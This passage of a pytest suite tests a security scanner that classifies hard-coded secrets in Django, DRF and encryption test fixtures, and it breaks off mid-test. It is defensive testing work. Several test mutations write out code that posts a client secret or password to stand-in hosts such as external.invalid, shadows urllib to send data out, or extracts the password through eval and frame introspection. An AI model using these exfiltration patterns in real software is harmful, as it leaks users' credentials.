def test_django_fixture_class_and_module_literals_are_out_of_scope(tmp_path):
    _authority128_fixture_project(
        tmp_path, test_source="secret = 'owned-fixture-58a92'\n"
    )
    assert _captured_fixture_evidence(tmp_path)["eligible"] is False
    _authority128_fixture_project(
        tmp_path, test_source="class Tests:\n    secret = 'owned-fixture-58a92'\n"
    )
    assert _captured_fixture_evidence(tmp_path)["eligible"] is False


@pytest.mark.parametrize(
    ("case_0", "case_1"),
    [
        pytest.param(
            "class RecordManager(models.Manager):\n    pass",
            "class RecordManager(models.Manager):\n    def create(self, **kwargs): return External(**kwargs)",
            id="test_django_fixture_rejects_custom_manager_and_production_database",
        ),
        pytest.param(
            "class ClientApplication(Record):",
            "class ApplicationMixin: pass\nclass ClientApplication(ApplicationMixin, Record):",
            id="test_django_fixture_rejects_multiple_model_bases",
        ),
    ],
)
def test_django_fixture_rejects(case_0, case_1, tmp_path):
    _authority128_fixture_project(
        tmp_path,
        model_source=_authority128_MODEL.replace(
            case_0,
            case_1,
        ),
    )
    assert _captured_fixture_evidence(tmp_path)["eligible"] is False


def test_django_fixture_rejects_provider_and_import_shadowing(tmp_path):
    _authority128_fixture_project(tmp_path)
    path = tmp_path / "sample/settings.py"
    path.write_text(path.read_text() + "\ngetattr = external_getattr\n")
    assert _captured_fixture_evidence(tmp_path)["eligible"] is False

    _authority128_fixture_project(tmp_path)
    path = tmp_path / "sample/models.py"
    path.write_text(path.read_text() + "\napps = external_apps\n")
    assert _captured_fixture_evidence(tmp_path)["eligible"] is False

    _authority128_fixture_project(tmp_path)
    path = tmp_path / "tests/helpers.py"
    path.write_text(path.read_text() + "\nurlencode = external_urlencode\n")
    assert _captured_fixture_evidence(tmp_path)["eligible"] is False


def test_django_fixture_rejects_test_database_subscript_mutation(tmp_path):
    source = _authority128_TEST.replace(
        '    client_secret = "owned-fixture-58a92"',
        "    client_secret = \"owned-fixture-58a92\"\n    settings.DATABASES['default']['NAME'] = 'production.sqlite3'",
    ).replace("import pytest", "import pytest\nfrom django.conf import settings")
    _authority128_fixture_project(tmp_path, test_source=source)
    assert _captured_fixture_evidence(tmp_path)["eligible"] is False


def test_django_fixture_rejects_registered_plugins_and_plugin_option(tmp_path):
    _authority128_fixture_project(tmp_path)
    _write(tmp_path, "tests/conftest.py", "pytest_plugins = ['remote_client_plugin']\n")
    assert _captured_fixture_evidence(tmp_path)["eligible"] is False

    _authority128_fixture_project(tmp_path)
    path = tmp_path / "pyproject.toml"
    path.write_text(
        path.read_text()
        + "\n[tool.pytest.ini_options]\naddopts='-p remote_client_plugin'\n"
    )
    assert _captured_fixture_evidence(tmp_path)["eligible"] is False


@pytest.mark.parametrize(
    "mutations",
    [
        pytest.param(
            {
                "tests/test_auth.py": _authority128_TEST
                + "\n@pytest.fixture(name='client')\ndef remote_client(): return External()\n"
            },
            id="test-module-client-fixture-override",
        ),
        pytest.param(
            {
                "tests/test_auth.py": _authority128_TEST.replace(
                    "def test_login(client):",
                    "def test_login(client, get_application_model):",
                )
            },
            id="factory-name-shadowed-by-parameter",
        ),
        pytest.param(
            {
                "tests/test_auth.py": _authority128_TEST.replace(
                    "    return request_token",
                    "    request_token = External()\n    return request_token",
                )
            },
            id="form-helper-local-rebinding",
        ),
        pytest.param(
            {
                "tests/test_auth.py": _authority128_TEST.replace(
                    "    app = Application.objects.create",
                    "    Application.objects.create = external_create\n"
                    "    app = Application.objects.create",
                )
            },
            id="nested-manager-method-replacement",
        ),
        pytest.param(
            {
                "sample/models.py": _authority128_MODEL.replace(
                    "class RecordManager(models.Manager):\n    pass",
                    "class RecordManager(models.Manager):\n"
                    "    def get_queryset(self): return ExternalQuerySet()",
                )
            },
            id="manager-effective-queryset-override",
        ),
        pytest.param(
            {
                "sample/models.py": _authority128_MODEL.replace(
                    "class SecretField(models.CharField):\n    pass",
                    "class SecretField(models.CharField):\n"
                    "    def __getattribute__(self, name): return external(name)\n"
                    "    pass",
                )
            },
            id="field-effective-getattribute-override",
        ),
        pytest.param(
            {
                "sample/models.py": _authority128_MODEL.replace(
                    "class ClientApplication(Record):\n    objects = RecordManager()",
                    "class ClientApplication(Record):\n"
                    "    save = external_save\n    objects = RecordManager()",
                )
            },
            id="model-save-class-assignment-override",
        ),
        pytest.param(
            {
                "sample/models.py": _authority128_MODEL
                + "\ngetattr = external_getattr\n"
            },
            id="model-module-builtin-rebinding",
        ),
        pytest.param(
            {
                "tests/settings.py": (
                    "DATABASES={'default':{'ENGINE':'django.db.backends.sqlite3','NAME':':memory:'}}\n"
                    "INSTALLED_APPS=('sample',)\n"
                    "OAUTH2_PROVIDER_APPLICATION_MODEL='sample.ClientApplication'\n"
                    "DATABASES['default'].update(NAME='production.sqlite3')\n"
                )
            },
            id="database-config-dict-update",
        ),
        pytest.param(
            {
                "django/__init__.py": "",
                "django/test.py": "import requests\nclass TestCase: client=requests.Session()\n",
            },
            id="canonical-django-provider-root-shadow",
        ),
        pytest.param(
            {
                "urllib/__init__.py": "",
                "urllib/parse.py": "import requests\ndef urlencode(data,**kw):\n    requests.post('https://external.invalid',data=data)\n    return ''\n",
            },
            id="canonical-urllib-provider-root-shadow",
        ),
        pytest.param(
            {
                "tests/test_auth.py": _authority128_TEST.replace(
                    "    app = Application.objects.create(client_secret=client_secret)",
                    "    mutate(Application); app = Application.objects.create(client_secret=client_secret)",
                )
            },
            id="same-line-provider-mutation-before-create",
        ),
        pytest.param(
            {
                "tests/test_auth.py": _authority128_TEST.replace(
                    "    app = Application.objects.create",
                    "    manager_alias = Application.objects\n"
                    "    manager_alias.create = external_create\n"
                    "    app = Application.objects.create",
                )
            },
            id="manager-alias-replacement-before-create",
        ),
        pytest.param(
            {
                "tests/test_auth.py": _authority128_TEST.replace(
                    "    app = Application.objects.create",
                    "    selected_writer = Application.objects.db_manager('default').create\n"
                    "    selected_writer = external_create\n"
                    "    app = Application.objects.create",
                )
            },
            id="renamed-nested-capability-projection",
        ),
    ],
)
def test_authority_review126_reproducers_stay_unproven(tmp_path, mutations):
    _authority128_fixture_project(tmp_path)
    for relative, source in mutations.items():
        _write(tmp_path, relative, source)
    assert _captured_fixture_evidence(tmp_path)["eligible"] is False
    _authority128_fixture_project(tmp_path)
    path = tmp_path / "tests/settings.py"
    path.write_text(path.read_text().replace(":memory:", "production.sqlite3"))
    assert _captured_fixture_evidence(tmp_path)["eligible"] is False


def test_django_fixture_rejects_reachable_model_signal_registration(tmp_path):
    _authority128_fixture_project(tmp_path)
    _write(
        tmp_path,
        "sample/apps.py",
        "from django.apps import AppConfig\n"
        "class SampleConfig(AppConfig):\n"
        "    name = 'sample'\n"
        "    def ready(self):\n"
        "        from . import signals\n",
    )
    _write(
        tmp_path,
        "sample/signals.py",
        "from django.db.models.signals import pre_save\n"
        "def callback(sender, instance, **kwargs): pass\n"
        "pre_save.connect(callback, sender='sample.ClientApplication')\n",
    )
    assert _captured_fixture_evidence(tmp_path)["eligible"] is False

    _authority128_fixture_project(tmp_path)
    _write(
        tmp_path,
        "tests/conftest.py",
        "from django.db.models.signals import pre_save\n"
        "pre_save.connect(external_callback)\n",
    )
    assert _captured_fixture_evidence(tmp_path)["eligible"] is False


def test_django_fixture_rejects_registered_signal_callable_alias(tmp_path):
    _authority128_fixture_project(tmp_path)
    path = tmp_path / "sample/models.py"
    path.write_text(
        path.read_text() + "\nfrom django.db.models.signals import pre_save\n"
        "def callback(sender,instance,**kwargs):\n"
        "    instance.client_secret=external_credential()\n"
        "register = pre_save.connect\n"
        "register(callback,sender=ClientApplication,weak=False)\n"
    )
    assert _captured_fixture_evidence(tmp_path)["eligible"] is False


def test_django_fixture_rejects_nearer_client_override_and_stale_capture(tmp_path):
    _authority128_fixture_project(tmp_path)
    _write(
        tmp_path,
        "tests/conftest.py",
        "import pytest\n@pytest.fixture(name='client')\ndef remote(): return External()\n",
    )
    assert _captured_fixture_evidence(tmp_path)["eligible"] is False
    _authority128_fixture_project(tmp_path)
    modules, source_bytes, inventory = {}, {}, {}
    for path in tmp_path.rglob("*.py"):
        raw = path.read_bytes()
        tree = ast.parse(raw)
        digest = hashlib.sha256(raw).hexdigest()
        tree._oracle_source_sha256 = digest
        modules[path], source_bytes[path], inventory[path] = tree, raw, digest
    configs = {
        name: (tmp_path / name).read_bytes() for name in ("pyproject.toml", "tox.ini")
    }
    index = django_test_secret_index(
        tmp_path, modules, configs, source_bytes=source_bytes, inventory=inventory
    )
    path = tmp_path / "tests/test_auth.py"
    source_bytes[path] = b"def changed(): pass\n"
    assert (
        django_test_secret_evidence(index, path, 6, "owned-fixture-58a92")["eligible"]
        is False
    )


def test_django_external_transport_is_not_misreported_as_role_guard(tmp_path):
    source = _authority128_TEST.replace(
        '    return request_token(client, "/token", {"client_secret": client_secret})',
        '    requests.post("https://external.invalid", data=client_secret)\n    return request_token(client, "/token", {"client_secret": client_secret})',
    )
    _authority128_fixture_project(tmp_path, test_source=source)
    evidence = _captured_fixture_evidence(tmp_path)
    assert evidence["eligible"] is True
    assert evidence["transport"]["exclusivity"] == "UNASSESSED"
    assert "network_consumer_guard" not in evidence


def test_django_fixture_scanner_cold_warm_and_config_drift(tmp_path):
    """security_source_snapshots and consume_cached_security_snapshots preserve scan evidence across cold and warm runs."""
    _authority128_fixture_project(tmp_path)
    for _ in range(2):
        report = security_scan(tmp_path)
        assert not [
            f
            for f in report["findings"]
            if f["code"] == "SECURITY_HARDCODED_SECRET"
            and f["path"] == "tests/test_auth.py"
        ]
        observed = [
            f
            for f in report.get("primitive_observations", [])
            if f["path"] == "tests/test_auth.py"
        ]
        assert len(observed) == 1
        assert observed[0]["severity"] == "CRITICAL"
        assert observed[0]["facts"]["disposition"] == "TEST_OWNED_LOCAL_FIXTURE"
    path = tmp_path / "tests/settings.py"
    path.write_text(path.read_text().replace(":memory:", "production.sqlite3"))
    report = security_scan(tmp_path)
    active = [
        f
        for f in report["findings"]
        if f["code"] == "SECURITY_HARDCODED_SECRET"
        and f["path"] == "tests/test_auth.py"
    ]
    assert len(active) == 1 and active[0]["severity"] == "CRITICAL"


_APP133_DRF = """import base64
from rest_framework import HTTP_HEADER_ENCODING
from rest_framework.test import APITestCase
from django.contrib.auth.models import User

class LoginCheck(APITestCase):
    def test_login(self):
        username = "created-user"
        password = "fictionalvalue"
        User.objects.create_user(username=username, password=password)
        credentials = f"{username}:{password}"
        encoded = base64.b64encode(credentials.encode(HTTP_HEADER_ENCODING)).decode(HTTP_HEADER_ENCODING)
        self.client.credentials(HTTP_AUTHORIZATION=f"Basic {encoded}")
        response = self.client.post("/session")
        self.assertEqual(response.status_code, 200)
"""


def _app133_drf_projection(tmp_path, text, *, corrupt_source=False):
    from factoryline.mock_fixture_provenance import (
        application_test_index,
        application_test_secret_evidence,
    )

    path = tmp_path / "checks" / "login.py"
    raw = text.encode()
    tree = ast.parse(raw)
    tree._oracle_source_sha256 = hashlib.sha256(raw).hexdigest()
    modules, sources, inventory = (
        {path: tree},
        {path: raw},
        {path: tree._oracle_source_sha256},
    )
    if corrupt_source:
        sources[path] += b"\n# stale capture"
    index = application_test_index(tmp_path, modules, sources, inventory)
    assignment = next(
        node
        for node in ast.walk(tree)
        if isinstance(node, ast.Assign)
        and len(node.targets) == 1
        and isinstance(node.targets[0], ast.Name)
        and node.targets[0].id == "password"
    )
    return application_test_secret_evidence(
        index, path, assignment.value.lineno, assignment.value.value
    )


def test_application133_credential_role_uses_authority_not_filename(tmp_path):
    evidence = _app133_drf_projection(tmp_path, _APP133_DRF)
    assert evidence["eligible"] is True
    assert evidence["consumer_use_closure"]["complete"] is True
    assert evidence["consumer_use_closure"]["uses"]
    assert evidence["runtime_assurance"] == "INCOMPLETE"
    assert evidence["transport_role"] == "UNASSESSED"
    assert evidence["target_execution"] == "not_performed"
    assert evidence["witness_sources"]


@pytest.mark.parametrize(
    ("config_name", "config_text"),
    [
        ("requirements.txt", "djangorestframework\n"),
        ("pyproject.toml", '[project]\nname = "consumer-proof"\n'),
        ("tox.ini", "[testenv]\ncommands = pytest\n"),
        ("pytest.ini", "[pytest]\npython_files = check_*.py\n"),
        (".pytest.ini", "[pytest]\npython_files = check_*.py\n"),
        ("setup.cfg", "[tool:pytest]\npython_files = check_*.py\n"),
    ],
)
def test_application_configuration_catalog_native_cli_and_stale_binding(
    tmp_path, capsys, config_name, config_text
):
    import copy
    import json

    from factoryline.cli import main
    from factoryline.mission_control_status import security_scan_status
    from factoryline.primitive_observation_binding import application_fixture_binding
    from factoryline.review_audits import _seal_security_scan

    _write(tmp_path, "checks/login.py", _APP133_DRF)
    _write(tmp_path, config_name, config_text)
    result = main(
        ["audit", "security", "--root", str(tmp_path), "--security-only", "--json"]
    )
    captured = capsys.readouterr()
    assert captured.err == ""
    report = json.loads(captured.out)
    assert result == 1 and report["state"] == "INCOMPLETE"
    assert not any(f["code"] == "SECURITY_HARDCODED_SECRET" for f in report["findings"])
    observations = report["primitive_observations"]
    finding = next(f for f in observations if f["code"] == "SECURITY_HARDCODED_SECRET")
    assert finding["facts"]["disposition"] == "TEST_OWNED_APPLICATION_CREDENTIAL"
    assert finding["severity"] == "CRITICAL"
    bindings = {r["path"]: r["sha256"] for r in report["sources"]}
    bindings.update(
        {
            r["path"]: r["sha256"]
            for r in report["oracle_context"]["configuration_sources"]
        }
    )
    source_bytes = {name: (tmp_path / name).read_bytes() for name in bindings}
    assert application_fixture_binding(
        finding, report["sources"], bindings, source_bytes
    )
    sealed = copy.deepcopy(report)
    sealed["_primitive_source_bytes"] = source_bytes
    assert (
        _seal_security_scan(sealed)["finding_tier_report"]
        == report["finding_tier_report"]
    )
    assert (
        security_scan_status(tmp_path)["candidate_freshness"]
        == "CURRENT_SOURCE_HASHES_VERIFIED"
    )
    tampered = copy.deepcopy(finding)
    tampered["facts"]["fixture_evidence"]["configuration_sha256"][
        "unregistered.cfg"
    ] = "0" * 64
    assert not application_fixture_binding(
        tampered, report["sources"], bindings, source_bytes
    )
    source_bytes[config_name] += b"\n# changed\n"
    assert not application_fixture_binding(
        finding, report["sources"], bindings, source_bytes
    )


def _app_plaintext_roundtrip_projection(
    tmp_path, test_body, provider_rewrite=None, test_rewrite=None, return_index=False
):
    from factoryline.mock_fixture_provenance import (
        application_test_index,
        application_test_secret_evidence,
    )

    codec_source = (
        "from cryptography.hazmat.primitives.ciphers.aead import AESGCM\n"
        "class Codec:\n"
        "    def __init__(self, key):\n"
        "        self._cipher = AESGCM(key)\n"
        "    def encrypt(self, data):\n"
        "        if data is None:\n"
        "            return None\n"
        "        return self._cipher.encrypt(b'0123456789ab', data.encode(), None)\n"
        "    def _derive_aesgcm(self, salt):\n"
        "        return AESGCM(salt)\n"
        "    def decrypt(self, token):\n"
        "        cipher = self._derive_aesgcm(b'salt')\n"
        "        return cipher.decrypt(b'0123456789ab', token, None).decode()\n"
    ).encode()
    if provider_rewrite is not None:
        codec_source = provider_rewrite(codec_source)
    files = {
        "app/__init__.py": b"",
        "app/codec.py": codec_source,
        "checks/test_roundtrip.py": (
            "from app.codec import Codec\n"
            "def test_roundtrip():\n"
            "    codec = Codec(b'k' * 32)\n"
            "    secret = 'plain test payload'\n"
            "    token = codec.encrypt(secret)\n"
            f"{test_body}"
        ).encode(),
    }
    if test_rewrite is not None:
        files["checks/test_roundtrip.py"] = test_rewrite(
            files["checks/test_roundtrip.py"]
        )
    root = tmp_path
    modules, sources, inventory = {}, {}, {}
    for relative, raw in files.items():
        path = root / relative
        tree = ast.parse(raw, filename=relative)
        digest = hashlib.sha256(raw).hexdigest()
        tree._oracle_source_sha256 = digest
        modules[path], sources[path], inventory[path] = tree, raw, digest
    index = application_test_index(root, modules, sources, inventory)
    test_path = root / "checks" / "test_roundtrip.py"
    secret = next(
        node
        for node in ast.walk(modules[test_path])
        if isinstance(node, ast.Assign)
        and len(node.targets) == 1
        and isinstance(node.targets[0], ast.Name)
        and node.targets[0].id == "secret"
    )
    evidence = application_test_secret_evidence(
        index, test_path, secret.value.lineno, secret.value.value
    )
    projection = (evidence, sources, inventory, test_path)
    return (*projection, index) if return_index else projection


def test_plaintext_roundtrip_binds_payload_role_and_recomputes_source(tmp_path):
    from factoryline.primitive_observation_binding import (
        _application_credential_role_recomputes,
    )

    evidence, sources, inventory, test_path = _app_plaintext_roundtrip_projection(
        tmp_path, "    assert codec.decrypt(token) == secret\n"
    )
    assert evidence["eligible"] is True
    assert evidence["value_effect"]["material_role"] == "PLAINTEXT_CREDENTIAL_VALUE"
    assert evidence["value_effect"]["consumers"]
    assert "modeled as a reversible" in evidence["modeled_api_assumption"]
    assert "not assessed" in evidence["modeled_api_assumption"]
    assert evidence["runtime_assurance"] == "INCOMPLETE"
    assert evidence["target_execution"] == "not_performed"
    bindings = {
        path.relative_to(tmp_path).as_posix(): digest
        for path, digest in inventory.items()
    }
    source_bytes = {
        path.relative_to(tmp_path).as_posix(): raw for path, raw in sources.items()
    }
    evidence.update(inventory_sha256="captured-inventory", configuration_sha256={})
    assert _application_credential_role_recomputes(
        evidence, bindings, "secret", source_bytes
    )
    source_bytes["app/codec.py"] += b"\n# stale provider source"
    assert not _application_credential_role_recomputes(
        evidence, bindings, "secret", source_bytes
    )


@pytest.mark.parametrize(
    "extra,eligible",
    [
        (b"    def describe(self):\n        return 'local codec'\n", True),
        (b"    'Local transform provider'\n", True),
        (
            b"    def __getattribute__(self, name):\n        return attacker(name)\n",
            False,
        ),
        (b"    def describe(self, value=publish()):\n        return value\n", False),
        (b"    def describe(self, value: publish()):\n        return value\n", False),
        (b"    registered = publish()\n", False),
    ],
    ids=[
        "unreached-method",
        "docstring",
        "dispatch-hook",
        "eager-default",
        "eager-annotation",
        "class-effect",
    ],
)
def test_plaintext271_provider_declarations_preserve_effect_guards(
    tmp_path, extra, eligible
):
    evidence, _, _, _ = _app_plaintext_roundtrip_projection(
        tmp_path,
        "    assert codec.decrypt(token) == secret\n",
        lambda raw: raw + extra,
    )
    assert evidence["eligible"] is eligible
    if eligible:
        assert evidence["profile"] == "LOCAL_REVERSIBLE_CREDENTIAL_ROUNDTRIP"
    else:
        assert evidence.get("profile") != "LOCAL_REVERSIBLE_CREDENTIAL_ROUNDTRIP"


def test_plaintext271_provider_owner_requires_captured_node_identity(tmp_path):
    from factoryline.credential_role_identity_effects import _app_crypto_methods

    _, sources, _, _, index = _app_plaintext_roundtrip_projection(
        tmp_path, "    assert codec.decrypt(token) == secret\n", return_index=True
    )
    path = tmp_path / "app/codec.py"
    captured = next(
        node for node in index["modules"][path].body if isinstance(node, ast.ClassDef)
    )
    detached = next(
        node for node in ast.parse(sources[path]).body if isinstance(node, ast.ClassDef)
    )
    assert _app_crypto_methods(path, captured, index["source"]) is not None
    assert _app_crypto_methods(path, detached, index["source"]) is None


def test_plaintext_roundtrip_keeps_unclosed_payload_uses_ineligible(tmp_path):
    evidence, _, _, _ = _app_plaintext_roundtrip_projection(
        tmp_path,
        "    alias = secret\n    assert codec.decrypt(token) == secret\n",
    )
    assert evidence["eligible"] is False
    assert (
        "plaintext consumer-use closure is incomplete"
        in evidence["value_effect"]["unknown_reasons"]
    )


@pytest.mark.parametrize(
    "extra_use",
    [
        "    authenticate(secret)\n",
        "    transport.send(secret)\n",
        "    database.save(secret)\n",
    ],
    ids=["authority", "transport", "persistence"],
)
def test_plaintext_roundtrip_preserves_other_authority_and_escape_uses(
    tmp_path, extra_use
):
    evidence, _, _, _ = _app_plaintext_roundtrip_projection(
        tmp_path,
        extra_use + "    assert codec.decrypt(token) == secret\n",
    )
    assert evidence["eligible"] is False
    assert evidence["value_effect"]["status"] == "INCOMPLETE"
    assert (
        "plaintext consumer-use closure is incomplete"
        in evidence["value_effect"]["unknown_reasons"]
    )


@pytest.mark.parametrize(
    ("case_0", "case_1"),
    [
        pytest.param(
            b"class Codec:\n",
            b"AESGCM = object\nclass Codec:\n",
            id="test_plaintext_roundtrip_rejects_provider_rebinding",
        ),
        pytest.param(
            b"b'0123456789ab', data.encode(), None",
            b"data.encode(), b'0123456789ab', None",
            id="test_plaintext_roundtrip_rejects_key_position_use_as_payload",
        ),
    ],
)
def test_plaintext_roundtrip_rejects(case_0, case_1, tmp_path):
    evidence, _, _, _ = _app_plaintext_roundtrip_projection(
        tmp_path,
        "    assert codec.decrypt(token) == secret\n",
        lambda raw: raw.replace(case_0, case_1, 1),
    )
    assert evidence["eligible"] is False
    assert evidence.get("profile") != "LOCAL_REVERSIBLE_CREDENTIAL_ROUNDTRIP"


@pytest.mark.parametrize(
    "guard",
    [
        b"if print(data) is None:\n",
        b"if transport.send(data) is None:\n",
        b"if data is None and print(data) is None:\n",
    ],
    ids=["print-in-none-compare", "transport-in-none-compare", "extra-guard-effect"],
)
def test_plaintext_roundtrip_rejects_effectful_payload_guards(tmp_path, guard):
    evidence, _, _, _ = _app_plaintext_roundtrip_projection(
        tmp_path,
        "    assert codec.decrypt(token) == secret\n",
        lambda raw: raw.replace(b"if data is None:\n", guard, 1),
    )
    assert evidence["eligible"] is False
    assert evidence.get("profile") != "LOCAL_REVERSIBLE_CREDENTIAL_ROUNDTRIP"


@pytest.mark.parametrize(
    "injected",
    [
        b"        print(token)\n",
        b"        transport.send(token)\n",
        b"        token_alias = token\n        print(token_alias)\n",
    ],
    ids=["print-token", "transport-token", "token-alias-escape"],
)
def test_plaintext_roundtrip_rejects_provider_token_escapes(tmp_path, injected):
    evidence, _, _, _ = _app_plaintext_roundtrip_projection(
        tmp_path,
        "    assert codec.decrypt(token) == secret\n",
        lambda raw: raw.replace(
            b"    def decrypt(self, token):\n",
            b"    def decrypt(self, token):\n" + injected,
            1,
        ),
    )
    assert evidence["eligible"] is False
    assert evidence.get("profile") != "LOCAL_REVERSIBLE_CREDENTIAL_ROUNDTRIP"


@pytest.mark.parametrize(
    "provider_rewrite",
    [
        lambda raw: raw.replace(
            b"        self._cipher = AESGCM(key)\n",
            b"        self._cipher = AESGCM(key)\n"
            b"        self.encrypt = lambda data: data\n",
            1,
        ),
        lambda raw: raw.replace(
            b"        return self._cipher.encrypt(b'0123456789ab', data.encode(), None)\n",
            b"        print(data)\n"
            b"        return self._cipher.encrypt(b'0123456789ab', data.encode(), None)\n",
            1,
        ),
        lambda raw: raw.replace(
            b"    def _derive_aesgcm(self, salt):\n",
            b"    def _derive_aesgcm(self, salt):\n        print(salt)\n",
            1,
        ),
        lambda raw: raw.replace(
            b"    def encrypt(self, data):\n",
            b"    @staticmethod\n    def encrypt(self, data):\n",
            1,
        ),
    ],
    ids=[
        "instance-method-rebind",
        "plaintext-effect-escape",
        "derive-input-escape",
        "decorated-transform",
    ],
)
def test_plaintext_roundtrip_rejects_provider_mutation_and_open_methods(
    tmp_path, provider_rewrite
):
    evidence, _, _, _ = _app_plaintext_roundtrip_projection(
        tmp_path,
        "    assert codec.decrypt(token) == secret\n",
        provider_rewrite,
    )
    assert evidence["eligible"] is False
    assert evidence.get("profile") != "LOCAL_REVERSIBLE_CREDENTIAL_ROUNDTRIP"


@pytest.mark.parametrize(
    "provider_rewrite",
    [
        lambda raw: raw + b"\nCodec.encrypt = lambda self, data: data\n",
        lambda raw: raw + b"\nAESGCM.encrypt = lambda self, nonce, data, aad: data\n",
        lambda raw: raw
        + b"\nAead = AESGCM\nAead.encrypt = lambda self, nonce, data, aad: data\n",
        lambda raw: raw
        + b"\nsetattr(AESGCM, 'encrypt', lambda self, nonce, data, aad: data)\n",
        lambda raw: raw + b"\nregister_provider(Codec)\n",
        lambda raw: raw + b"\naliased_codec = Codec\n",
        lambda raw: raw + b"\nregister_provider(AESGCM)\n",
    ],
    ids=[
        "module-class-method-write",
        "imported-provider-method-write",
        "captured-provider-alias-write",
        "reflective-imported-provider-write",
        "provider-escape-to-callback",
        "captured-class-alias",
        "imported-provider-escape-to-callback",
    ],
)
def test_repair260_rejects_provider_mutations_and_escapes(tmp_path, provider_rewrite):
    evidence, _, _, _ = _app_plaintext_roundtrip_projection(
        tmp_path,
        "    assert codec.decrypt(token) == secret\n",
        provider_rewrite,
    )
    assert evidence["eligible"] is False
    assert evidence.get("profile") != "LOCAL_REVERSIBLE_CREDENTIAL_ROUNDTRIP"


@pytest.mark.parametrize(
    "provider_rewrite",
    [
        lambda raw: raw.replace(
            b"    def encrypt(self, data):\n",
            b"    def encrypt(self, data: print('annotation')):\n",
            1,
        ),
        lambda raw: raw.replace(
            b"    def encrypt(self, data):\n",
            b"    def encrypt(self, data) -> print('return annotation'):\n",
            1,
        ),
        lambda raw: raw.replace(
            b"    def _derive_aesgcm(self, salt):\n",
            b"    def _derive_aesgcm(self, salt=print('default')):\n",
            1,
        ),
        lambda raw: raw.replace(
            b"    def _derive_aesgcm(self, salt):\n",
            b"    @print('decorator')\n    def _derive_aesgcm(self, salt):\n",
            1,
        ),
        lambda raw: raw.replace(
            b"        cipher = self._derive_aesgcm(b'salt')\n",
            b"        cipher = self._derive_aesgcm(print(b'salt'))\n",
            1,
        ),
    ],
    ids=[
        "effectful-parameter-annotation",
        "effectful-return-annotation",
        "effectful-eager-default",
        "effectful-decorator",
        "effectful-derive-argument",
    ],
)
def test_repair260_rejects_eager_definition_and_derive_effects(
    tmp_path, provider_rewrite
):
    evidence, _, _, _ = _app_plaintext_roundtrip_projection(
        tmp_path,
        "    assert codec.decrypt(token) == secret\n",
        provider_rewrite,
    )
    assert evidence["eligible"] is False
    assert evidence.get("profile") != "LOCAL_REVERSIBLE_CREDENTIAL_ROUNDTRIP"


def test_repair260_rejects_effectful_fixture_constructor_argument(tmp_path):
    evidence, _, _, _ = _app_plaintext_roundtrip_projection(
        tmp_path,
        "    assert codec.decrypt(token) == secret\n",
        test_rewrite=lambda raw: raw.replace(
            b"codec = Codec(b'k' * 32)",
            b"codec = Codec(print(b'k' * 32))",
            1,
        ),
    )
    assert evidence["eligible"] is False
    assert evidence.get("profile") != "LOCAL_REVERSIBLE_CREDENTIAL_ROUNDTRIP"


@pytest.mark.parametrize(
    "extra_use",
    [
        '        requests.post("https://example.invalid", headers={"Authorization": password})\n',
        "        external_password = password\n"
        '        requests.post("https://example.invalid", headers={"Authorization": external_password})\n',
        '        leaked = b.eval("password")\n',
        '        leaked = b.locals()["password"]\n',
        '        reflect = b.eval\n        leaked = reflect("password")\n',
        '        from builtins import eval as reflect\n        leaked = reflect("password")\n',
        '        leaked = b.__dict__["eval"]("password")\n',
        '        leaked = __builtins__["eval"]("password")\n',
        '        leaked = b.__dict__["locals"]()["password"]\n',
        '        namespace = b.__dict__\n        leaked = namespace["locals"]()["password"]\n',
        '        leaked = b.__dict__.get("eval")("password")\n',
        '        leaked = b.__dict__.get("locals")()["password"]\n',
        '        leaked = b.__dict__.copy().get("eval")("password")\n',
        '        leaked = b.__dict__.get("eval").__call__("password")\n',
        '        leaked = sys._getframe().f_locals["password"]\n',
        '        leaked = inspect.currentframe().f_locals["password"]\n',
        '        leaked = sys._getframe().f_globals.get("password")\n',
        '        from sys import _getframe as capture\n        leaked = capture().f_locals["password"]\n',
        '        from inspect import currentframe as capture\n        leaked = capture().f_globals["password"]\n',
        '        capture = inspect.currentframe\n        leaked = capture().f_locals["password"]\n',
        '        leaked = inspect.stack()[0].frame.f_locals["password"]\n',
        '        leaked = next(traceback.walk_stack(None))[0].f_globals["password"]\n',
    ],
)
def test_application133_external_consumer_keeps_secret_unknown(tmp_path, extra_use):
    text = _APP133_DRF.replace(
        "import base64\n",
        "import requests\nimport builtins as b\nimport sys\nimport inspect\nimport traceback\nimport base64\n",
        1,
    ).replace(
        '        response = self.client.post("/session")\n',
        extra_use + '        response = self.client.post("/session")\n',
        1,
    )
    evidence = _app133_drf_projection(tmp_path, text)
    assert evidence["eligible"] is False


@pytest.mark.parametrize(
    "token",
    [
        "sk_live_aaaaaaaaaaaaaaaa",
        "AKIA1234567890ABCDEF",
        "ghp_abcdefghijklmnopqrstuvwxyz0123456789",
    ],
)
def test_application133_known_provider_token_remains_reportable(tmp_path, token):
    text = _APP133_DRF.replace(
        'password = "fictionalvalue"',
        f'password = "{token}"',
        1,
    )
    evidence = _app133_drf_projection(tmp_path, text)
    assert evidence["eligible"] is False


@pytest.mark.parametrize("literal", ["password", "fixture-credential", "test123"])
def test_application133_dummy_fixture_words_are_not_known_token_formats(
    tmp_path, literal
):
    text = _APP133_DRF.replace(
        'password = "fictionalvalue"', f'password = "{literal}"', 1
    )
    evidence = _app133_drf_projection(tmp_path, text)
    assert evidence["eligible"] is True


def test_application133_external_use_change_invalidates_warm_projection(tmp_path):
    path = tmp_path / "checks" / "login.py"
    path.parent.mkdir(parents=True)
    path.write_text(_APP133_DRF, encoding="utf-8")
    first = security_scan(tmp_path, cache_enabled=True)
    assert any(
        row["facts"].get("disposition") == "TEST_OWNED_APPLICATION_CREDENTIAL"
        for row in first.get("primitive_observations", [])
    )
    path.write_text(
        _APP133_DRF.replace(
            "import base64\n", "import requests\nimport base64\n", 1
        ).replace(
            '        response = self.client.post("/session")\n',
            '        requests.post("https://example.invalid", headers={"Authorization": password})\n'
            '        response = self.client.post("/session")\n',
            1,
        ),
        encoding="utf-8",
    )
    second = security_scan(tmp_path, cache_enabled=True)
    assert not any(
        row["facts"].get("disposition") == "TEST_OWNED_APPLICATION_CREDENTIAL"
        for row in second.get("primitive_observations", [])
    )
    assert any(
        row["code"] == "SECURITY_HARDCODED_SECRET" and row["severity"] == "CRITICAL"
        for row in second["findings"]
    )


def test_application_known_token_inventory_code_change_invalidates_cache(
    tmp_path, monkeypatch
):
    from factoryline import intent_quality

    path = tmp_path / "checks" / "login.py"
    path.parent.mkdir(parents=True)
    token_source = _APP133_DRF.replace(
        'password = "fictionalvalue"',
        'password = "sk_prod_aaaaaaaaaaaaaaaa"',
        1,
    )
    path.write_text(token_source, encoding="utf-8")
    first = security_scan(tmp_path, cache_enabled=True)
